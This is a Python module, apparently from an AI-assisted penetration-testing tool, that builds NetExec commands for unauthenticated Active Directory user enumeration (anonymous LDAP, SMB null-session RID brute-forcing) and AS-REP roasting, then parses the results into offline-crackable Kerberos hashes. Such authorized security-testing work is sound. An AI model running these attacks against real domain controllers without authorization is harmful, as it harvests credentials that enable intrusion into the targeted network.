"""Unauthenticated Active Directory enumeration and AS-REP roasting with NetExec.

The first acting step of the escalation chain, and the one that needs no credential: against
a domain controller, build a user list from an anonymous LDAP bind or an SMB null session,
then ask for an AS-REP for each user whose account has Kerberos pre-authentication turned off.
Those replies are offline-crackable, so any one of them can become the first foothold
credential in the depot, which is what escalation_paths needs a route to start from.

Like the SharpHound collector this is DATA, not free-form: the model picks the playbook and
its parameters (the DC and the domain), never the argument vector. The runner execs NetExec
(nxc) with no shell. Nothing is written to the target: an anonymous bind, a null session and
an AS-REQ are read-only on the directory, and AS-REP roasting sends no password, so it cannot
lock an account out. There is no secret in the argument vector here (the whole point is that
it is unauthenticated), so unlike collection there is nothing to mask.

What it does NOT do: it does not crack the hashes (that is an offline step, operator or a
crack tool), and a user whose pre-auth is on yields nothing. An empty result is an answer, not
a failure: it means no account on that DC had pre-auth disabled, or the DC refused anonymous
enumeration.
"""

from __future__ import annotations

import ipaddress
import re

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from ..policy.scope import ActionClass
from . import kerbuser
from .kerbuser import CANDIDATES_FILE, MAX_CANDIDATES, parse_kerberos_users
# a candidate account name for the Kerberos username check: plain sAMAccountName characters
_CANDIDATE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$")

# A sAMAccountName as the directory stores one: letters, digits and a few punctuation marks,
# a trailing $ for a computer account. No spaces or control characters, so nothing a parsed
# line carries can turn into another argument.
_SAM = re.compile(r"^[A-Za-z0-9._-]{1,64}\$?$")
_DOMAIN = re.compile(r"^[A-Za-z0-9.-]{1,253}$")
MAX_USERS = 20000  # a guard on how large a parsed or supplied user list may be

# NetExec prints one line per found principal. LDAP --users: the username sits in a known
# column; SMB --rid-brute: "DOMAIN\name (SidTypeUser)". Both are matched here, nothing else.
_RID_USER = re.compile(r"\\([^\s\\()]{1,64}\$?)\s*\(SidTypeUser\)", re.I)
_LDAP_USER = re.compile(r"^LDAP\s+\S+\s+\d+\s+\S+\s+([A-Za-z0-9._-]{1,64}\$?)\b")
# An AS-REP hash as NetExec / impacket emit it: $krb5asrep$23$user@REALM:<hex>...
# Some versions drop the "23$" etype, so it is optional here (the depot's own parser,
# identify_hash, classifies the exact etype when the hash is stored).
_ASREP = re.compile(r"\$krb5asrep\$(?:\d+\$)?([^@\s:$]{1,64})@([^:\s$]{1,253}):", re.I)


class Mode:
    users_ldap = "users_ldap"  # anonymous LDAP bind -> user list
    rid_brute = "rid_brute"  # SMB null session, RID cycling -> user list
    asrep = "asrep"  # AS-REP roast a user list -> crackable hashes
    kerberos = "kerberos"  # ask the KDC which candidate names exist, then roast those


# The whole playbook is unauthenticated, so it is the lowest active class: it sends LDAP/SMB
# reads and AS-REQs (no password), writes nothing to the directory and cannot lock an account.
ACTION_CLASS = ActionClass.active_safe


class ReconSpec(BaseModel):
    """What the operator (through the model) chooses: the DC to ask and the domain. No credential."""

    model_config = ConfigDict(extra="forbid")

    domain_controller: str  # the DC's address, the plan's policy target
    domain: str
    user_source: str = Mode.rid_brute  # how the user list is built before roasting
    candidates: list[str] = []  # user_source kerberos: the names to ask the KDC about

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    @field_validator("user_source")
    @classmethod
    def _source(cls, value: str) -> str:
        if value not in (Mode.rid_brute, Mode.users_ldap, Mode.kerberos):
            raise ValueError(f"user_source: {Mode.rid_brute}, {Mode.users_ldap} or {Mode.kerberos}")
        return value

    @field_validator("candidates")
    @classmethod
    def _candidates(cls, value: list[str]) -> list[str]:
        """Candidate account names: plain sAMAccountNames, unique, in the order given."""
        names, seen = [], set()
        for name in value:
            name = name.strip()
            if not name:
                continue
            if not _CANDIDATE.match(name):
                raise ValueError("candidates: account names only (letters, digits, . _ -), no realm and no spaces")
            if name.lower() not in seen:
                seen.add(name.lower())
                names.append(name)
        if len(names) > MAX_CANDIDATES:
            raise ValueError(f"candidates: at most {MAX_CANDIDATES} names in one run")
        return names

    @model_validator(mode="after")
    def _source_and_candidates(self) -> ReconSpec:
        if self.user_source == Mode.kerberos and not self.candidates:
            raise ValueError(f"user_source {Mode.kerberos} needs candidates: the names to ask the KDC about")
        if self.user_source != Mode.kerberos and self.candidates:
            raise ValueError("candidates only go with user_source kerberos")
        return self

    @field_validator("domain_controller")
    @classmethod
    def _dc(cls, value: str) -> str:
        value = value.strip()
        try:
            ipaddress.ip_address(value)
        except ValueError:
            if not _DOMAIN.match(value):
                raise ValueError("domain controller: an IP address or a hostname")
        return value

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip()
        if not _DOMAIN.match(value):
            raise ValueError("domain: a DNS name such as corp.local")
        return value


def build_argv(spec: ReconSpec, mode: str, *, userfile: str | None = None, outfile: str | None = None) -> list[str]:
    """The exact argument vector for one NetExec run. No shell, no credential.

    userfile: a path the runner wrote the user list to, for the asrep mode. outfile: where
    NetExec should also write the hashes (the runner reads it back as well as stdout).
    """
    if mode == Mode.kerberos:
        return build_kerberos_argv(spec, userfile or CANDIDATES_FILE)
    if mode == Mode.users_ldap:
        return ["nxc", "ldap", spec.domain_controller, "-u", "", "-p", "", "--users"]
    if mode == Mode.rid_brute:
        return ["nxc", "smb", spec.domain_controller, "-u", "", "-p", "", "--rid-brute"]
    if mode == Mode.asrep:
        if not userfile:
            raise ValueError("asrep mode needs a user list file")
        argv = ["nxc", "ldap", spec.domain_controller, "-u", userfile, "-p", "",
                "--kdcHost", spec.domain_controller, "--asreproast"]
        if outfile:
            argv.append(outfile)
        return argv
    raise ValueError(f"unknown recon mode: {mode}")


# The Kerberos username check itself (nmap's krb5-enum-users) is tools/kerbuser.py: it runs nmap,
# and this module is checked against NetExec's help.


def build_kerberos_argv(spec: ReconSpec, userfile: str) -> list[str]:
    """nmap's Kerberos username check for this spec: the realm is the domain, the names the list."""
    return kerbuser.build_kerberos_argv(spec.domain_controller, spec.domain, userfile)


def render_command(spec: ReconSpec, mode: str) -> str:
    """A human-readable one-liner for the plan and the evidence log. Nothing to mask (unauth)."""
    argv = build_argv(spec, mode, userfile=CANDIDATES_FILE if mode == Mode.kerberos else ("<users>" if mode == Mode.asrep else None),
                       outfile="<hashes>" if mode == Mode.asrep else None)
    return " ".join(argv)


# -- what the tool itself said ---------------------------------------------------------------
# The first live lab run lost the reason of three empty enumerations: the artifact kept the user
# list (empty) and nothing of the tool's own lines. These keep them, bounded, for the artifact and
# a short sample on the plan, so a refused connection, a null session the server will not have and
# a domain that simply answered are three different things to the reader. NEVER applied to a roast's
# output: that holds hashes.
_ANSI_CLEAN = re.compile(r"\x1b\[[0-9;]*m")
MAX_SAID_LINES = 60
MAX_SAID_CHARS = 6000
_SECRET_LINE = re.compile(r"\$krb5|\$NT\$|:[0-9a-f]{32}:", re.I)


def tool_said(text: str) -> str:
    """The tool's own closing lines: ANSI stripped, any line that could carry a hash left out,
    each line bounded, the whole bounded. Target text: for the artifact, and a sample for the plan."""
    lines = []
    for raw in text.splitlines():
        line = " ".join(_ANSI_CLEAN.sub("", raw).split())
        if not line or _SECRET_LINE.search(line):
            continue
        lines.append(line[:300])
    out, used = [], 0
    for line in reversed(lines[-MAX_SAID_LINES:]):
        if used + len(line) + 1 > MAX_SAID_CHARS:
            break
        out.append(line)
        used += len(line) + 1
    return "\n".join(reversed(out))




# -- what NetExec says about the host -------------------------------------------------------------
# Verified against the installed NetExec 1.5.1 (protocols/smb.py, print_host_info(), read
# 2026-12-11). Before it tries any login NetExec prints, on its standard `[*]` line (shown by
# default), one description of the host:
#   [*] Windows Server 2019 Build 17763 x64 (name:CASTELBLACK) (domain:north.sevenkingdoms.local)
#       (signing:False) (SMBv1:False)[ (NTLM:False)][ (Guest Auth:True)][ (DC:True)][ (Null Auth:True)]
# Each parenthesis is emitted only when its fact is set, except the first four. Nothing in the
# line is the target's own text except the name and the domain, which NetExec read from it; they
# are kept as host names (bounded, plain characters only), as a scan's are.
_HOST_LINE = re.compile(
    r"\(name:(?P<name>[^)]{0,255})\)\s*\(domain:(?P<domain>[^)]{0,255})\)\s*"
    r"\(signing:(?P<signing>True|False)\)\s*\(SMBv1:(?P<v1>True|False)\)(?P<rest>.{0,200})$")
_FLAG = {
    "ntlm": re.compile(r"\(NTLM:(?P<ntlm>True|False)\)"),
    "guest": re.compile(r"\(Guest Auth:(?P<guest>True|False)\)"),
    "dc": re.compile(r"\(DC:(?P<dc>True|False)\)"),
    "null_auth": re.compile(r"\(Null Auth:(?P<null_auth>True|False)\)"),
}
_PLAIN = re.compile(r"^[A-Za-z0-9_.\- ]{1,255}$")
MAX_HOST_FACTS = 64


def parse_smb_host_line(text: str) -> list[dict]:
    """Every host NetExec described over SMB in this output: its names, whether it requires SMB
    signing, and the other facts of that line. Bounded, and nothing that is not a plain name or a
    boolean. A line of another shape is skipped."""
    out, seen = [], set()
    for raw in _ANSI_CLEAN.sub("", text).splitlines():
        if "(signing:" not in raw or "(name:" not in raw:
            continue
        m = _HOST_LINE.search(raw.strip())
        if not m:
            continue
        name = m.group("name").strip()
        if not _PLAIN.match(name) or (name, m.group("signing")) in seen:
            continue
        seen.add((name, m.group("signing")))
        fact = {"name": name[:63], "signing": m.group("signing") == "True", "smbv1": m.group("v1") == "True",
                "os": "", "domain": "", "dc": False}
        before = raw[:m.start()].rstrip()
        # the description in front of the name: NetExec's own wording for the system, if it got one
        described = re.search(r"\[\*\]\s*(?P<os>[A-Za-z][^(){]{3,80}?)\s*$", before)
        if described:
            fact["os"] = described.group("os").strip()[:80]
        domain = m.group("domain").strip()
        if _PLAIN.match(domain):
            fact["domain"] = domain[:63] if len(domain) <= 63 else domain[-63:]
        rest = m.group("rest")
        for key, pattern in _FLAG.items():
            if (found := pattern.search(rest)):
                fact[key] = found.group(key) == "True"
        out.append(fact)
        if len(out) >= MAX_HOST_FACTS:
            break
    return out


def parse_users(text: str) -> list[str]:
    """Pull sAMAccountNames out of a NetExec --users or --rid-brute run. Unique, sorted, capped.

    Only names that match the strict sAMAccountName shape are kept, so a crafted description or
    hostname in the output cannot smuggle anything through.
    """
    found: set[str] = set()
    for line in text.splitlines():
        rid = _RID_USER.search(line)
        if rid and _SAM.match(rid.group(1)):
            found.add(rid.group(1))
            continue
        ldap = _LDAP_USER.match(line.strip())
        if ldap and _SAM.match(ldap.group(1)) and ldap.group(1).lower() not in ("users", "guest-disabled"):
            found.add(ldap.group(1))
    return sorted(found)[:MAX_USERS]


def parse_asrep(text: str) -> list[dict]:
    """Pull AS-REP hashes out of a run: one {account, realm, hash} per crackable principal.

    The hash is the whole $krb5asrep$... token, ready for the depot as a crackable secret.
    """
    out: list[dict] = []
    seen: set[str] = set()
    for line in text.splitlines():
        line = line.strip()
        match = _ASREP.search(line)
        if not match:
            continue
        account, realm = match.group(1), match.group(2)
        token = line[line.index("$krb5asrep$"):]
        if not _SAM.match(account) or token in seen:
            continue
        seen.add(token)
        out.append({"account": account, "realm": realm, "hash": token})
    return out
